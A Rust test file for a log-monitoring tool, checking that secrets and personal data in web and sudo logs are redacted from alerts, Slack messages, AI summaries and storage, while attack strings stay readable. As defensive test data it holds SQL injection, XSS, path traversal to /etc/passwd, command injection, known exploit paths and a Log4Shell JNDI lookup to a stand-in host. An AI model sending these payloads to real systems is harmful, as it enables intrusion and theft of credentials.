//! Secrets and personal data in logs must not reach an alert, an AI or the database.
#![expect(clippy::unwrap_used)]

use awas::ai::facts;
use awas::detect::Detector;
use awas::engine::Engine;
use awas::net::Allowlist;
use awas::notify::alert_text;
use awas::parse::{Format, parse_line};
use awas::rules::Rules;
use awas::slack;

/// Everything that is stored or sent about these log lines.
fn everything(format: Format, lines: &[String]) -> String {
    let rules = Rules::load(None).unwrap();
    let mut detector = Detector::default();
    let mut engine = Engine::new(60.0, 1, Vec::new());
    for line in lines {
        let record = parse_line(format, line, 0).unwrap();
        for signal in detector.observe(&record, &rules, &Allowlist::default(), 0) {
            engine.apply(&signal, &rules);
        }
    }
    let mut out = serde_json::to_string(&detector).unwrap();
    let found = engine.into_ranked();
    assert!(!found.is_empty(), "nothing was detected in {lines:?}");
    for incident in &found {
        out += &serde_json::to_string(incident).unwrap();
        out += &alert_text(incident, &rules, "web-1");
        out += &slack::alert(incident, &rules, "web-1").to_string();
        out += &facts(incident, &rules).to_string();
    }
    out
}

fn sample_of(out: &str) -> &str {
    let start = out.find("\"sample\"").unwrap_or(0);
    out[start..].split("\",").next().unwrap()
}

fn web(target: &str, agent: &str) -> String {
    let line = format!(
        r#"198.51.100.7 - - [17/Dec/2026:10:00:00 +0000] "GET {target} HTTP/1.1" 200 99 "-" "{agent}""#
    );
    everything(Format::Web, &vec![line; 3])
}

#[test]
fn web_requests() {
    const ATTACK: &str = "id=1%27%20UNION%20SELECT%201,2--";
    let mut leaks = Vec::new();
    for (target, secret) in [
        ("/a?ATTACK&password=hunter2", "hunter2"),
        ("/a?ATTACK&password=hunt'er2", "er2"),
        ("/a?ATTACK&password=my%20horse%20battery", "battery"),
        ("/a?ATTACK&pass%77ord=hunter2", "hunter2"),
        ("/a?ATTACK&p%2561ssword=hunter2", "hunter2"),
        ("/a?ATTACK&kata_sandi=rahasia99", "rahasia99"),
        ("/a?ATTACK&x=hunter2", "hunter2"),
        (
            "/a?ATTACK&data=%7B%22password%22:%22my%20horse%22%7D",
            "horse",
        ),
        ("/a?ATTACK&next=/login%3Fpassword%3Dhunter2", "hunter2"),
        ("/a?ATTACK&email=budi@example.com", "budi"),
        ("/a?ATTACK&email=budi%40example.com", "budi"),
        ("/a?ATTACK&q=%3Cb%3Ebudi%40example.com", "budi"),
        ("/a?ATTACK&name=Budi%20O'Santoso", "Santoso"),
        ("/a?ATTACK&phone=%2B628123456789", "8123456789"),
        ("/a?ATTACK&nik=3171234567890001", "3171234567890001"),
        ("/a?ATTACK&q=(4111%201111%201111%201111)", "1111 1111"),
        ("/a?ATTACK&code=493021", "493021"),
        ("/a?PASSWORD=hunter2&ATTACK", "hunter2"),
        ("/a?user[password]=hunter2&ATTACK", "hunter2"),
        ("/a?user%5Bpassword%5D=hunter2&ATTACK", "hunter2"),
        ("/a?ATTACK;password=hunter2", "hunter2"),
        ("/a?ATTACK%26password=hunter2", "hunter2"),
        ("/a?hunter2&ATTACK", "hunter2"),
        ("/a?ATTACK&password=", "nothing-here"),
        ("/a?ATTACK&password=(hunter2)", "hunter2"),
        ("/a?ATTACK&t=$hunter2$", "hunter2"),
        ("/a?ATTACK&t=hun|ter2;x", "ter2"),
        ("/a?ATTACK&t=O'Santoso", "Santoso"),
        ("/a?ATTACK&t=(hunter2)--", "hunter2"),
        ("/a?ATTACK&d=%7B%22pw%22:%22hunter2%22%7D", "hunter2"),
        ("/a?ATTACK&d=%7B'pw':'hunter2'%7D", "hunter2"),
        (
            "/a?ATTACK&d=%5C%22password%5C%22:%5C%22hunter2%5C%22",
            "hunter2",
        ),
        ("/a?ATTACK&u=https://x.example/cb%3Ft%3Dhunter2", "hunter2"),
        (
            "/a?ATTACK&u=https://x.example/cb%23access_token%3Dhunter2",
            "hunter2",
        ),
        ("/a?id=1'%20OR%20password='hunter2'--", "hunter2"),
        (
            "/a?id=1'%20UNION%20SELECT%20'ghp_16C7e42F292c6912E7710c838347Ae178B4a'--",
            "292c6912",
        ),
        (
            "/a?id=1'%20UNION%20SELECT%201--%20-----BEGIN%20RSA%20PRIVATE%20KEY-----%20abcd",
            "abcd",
        ),
        ("/user/budi%2540example.com?ATTACK", "budi"),
        ("/a;jsessionid=AB12CD34?ATTACK", "AB12CD34"),
        ("/reset/kq8zp2?ATTACK", "kq8zp2"),
        ("/u/9f86d081884c7d659a2feaa0c55ad015?ATTACK", "9f86d081"),
        (
            "/u/3f2504e0-4f89-41d3-9a0c-0305e82c3301?ATTACK",
            "0305e82c3301",
        ),
        ("/budi@example.com/a?ATTACK", "budi"),
        ("/a?id=1'%20UNION%20SELECT%20'sk-ant-REDACTED", "abc123"),
        (
            "/a?id=1'%20UNION%20SELECT%20'wJalrXUtnFEMIK7MDENGbPxRfiCY",
            "wJalrXUtnFEMI",
        ),
        (
            "/a?id=http://bob:hun/ter2@evil.example/'%20UNION%20SELECT%201,2--",
            "ter2",
        ),
        (
            "/hooks.slack.com/services/T0AAAAAAA/B0BBBBBBB/xYz12AbC34dEf56?ATTACK",
            "xYz12AbC",
        ),
    ] {
        let out = web(&target.replace("ATTACK", ATTACK), "x");
        if out.contains(secret) {
            leaks.push(format!("{target}: {}", sample_of(&out)));
        }
    }
    assert!(leaks.is_empty(), "{leaks:#?}");
    let out = web("/.env", "sqlmap/1.8 (budi@example.com; token=hunter2)");
    assert!(!out.contains("budi") && !out.contains("hunter2"), "{out}");
}

#[test]
fn commands() {
    for (command, secret) in [
        ("/usr/bin/mysql -u root -phunter2", "hunter2"),
        ("/usr/bin/mysql --password 'my horse' x", "horse"),
        ("/usr/bin/curl -u bob:hunter2 https://x.example", "hunter2"),
        ("/usr/bin/curl -H 'X-Api-Key: hunter2' x", "hunter2"),
        (
            "/usr/bin/curl -H 'Authorization: Token hunter2' x",
            "hunter2",
        ),
        ("/bin/sh -c 'echo root:hunter2 | chpasswd'", "hunter2"),
        ("/bin/sh -c 'echo hunter2 | passwd --stdin bob'", "hunter2"),
        ("/usr/bin/htpasswd -b /etc/x bob hunter2", "hunter2"),
        ("/usr/bin/openssl enc -pass pass:hunter2", "hunter2"),
        ("/usr/bin/env PGPASSWORD=hunter2 psql", "hunter2"),
        ("/usr/bin/redis-cli -a hunter2 info", "hunter2"),
    ] {
        let line = format!(
            "2026-12-17T10:00:00+00:00 web-1 sudo: bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND={command}"
        );
        let out = everything(Format::Auth, &[line]);
        assert!(!out.contains(secret), "{command}: {}", sample_of(&out));
    }
}

/// An alert that hides everything is of no use.
#[test]
fn attacks_stay_readable() {
    for (target, shown) in [
        (
            "/item?id=1%27%20UNION%20SELECT%20user,pass%20FROM%20users--",
            "/item?id=1' UNION SELECT user,pass FROM users--",
        ),
        ("/d?file=../../../etc/passwd", "/d?file=../../../etc/passwd"),
        (
            "/?x=%3Cscript%3Ealert(1)%3C/script%3E",
            "/?x=<script>alert(1)</script>",
        ),
        ("/?x=$%7Bjndi:ldap://evil.example/a%7D", "${jndi:ldap"),
        ("/shell.php?cmd=whoami", "cmd=whoami"),
        ("/?x=1'%20OR%20'1'='1", "x=1' OR '1'='1"),
        ("/?q=1%20AND%20SLEEP(5)", "q=1 AND SLEEP(5)"),
        ("/?x=;cat%20/etc/passwd", "x=;cat /etc/passwd"),
        (
            "/?x=%7B%7B7*7%7D%7D%20UNION%20SELECT%201,2--",
            "x={{7*7}} UNION SELECT 1,2--",
        ),
        (
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        ),
        (
            "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php?x=../../etc/passwd",
            "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php?x=../../etc/passwd",
        ),
    ] {
        let out = web(target, "x");
        assert!(out.contains(shown), "{target}: {}", sample_of(&out));
    }
}
